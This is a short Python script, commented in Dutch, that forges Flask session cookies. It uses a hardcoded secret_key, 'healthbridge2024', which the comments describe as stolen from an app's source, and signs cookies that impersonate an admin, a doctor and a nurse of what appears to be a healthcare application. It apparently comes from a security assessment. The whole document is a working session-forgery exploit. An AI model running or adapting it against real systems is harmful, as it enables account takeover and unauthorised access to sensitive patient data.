from flask import Flask
from flask.sessions import SecureCookieSessionInterface

# secret_key gestolen uit app.py:16 (CWE-798 / OWASP A02)
SECRET = 'healthbridge2024'

app = Flask(__name__)
app.secret_key = SECRET

si = SecureCookieSessionInterface()
s = si.get_signing_serializer(app)

users = ['dr.peeters', 'admin', 'nurse.leclercq']

print("=== Flask Session Forgery ===")
print(f"Gestolen secret_key: {SECRET}\n")

for user in users:
    cookie = s.dumps({"user": user})
    print(f"[{user}]")
    print(f"  {cookie}\n")
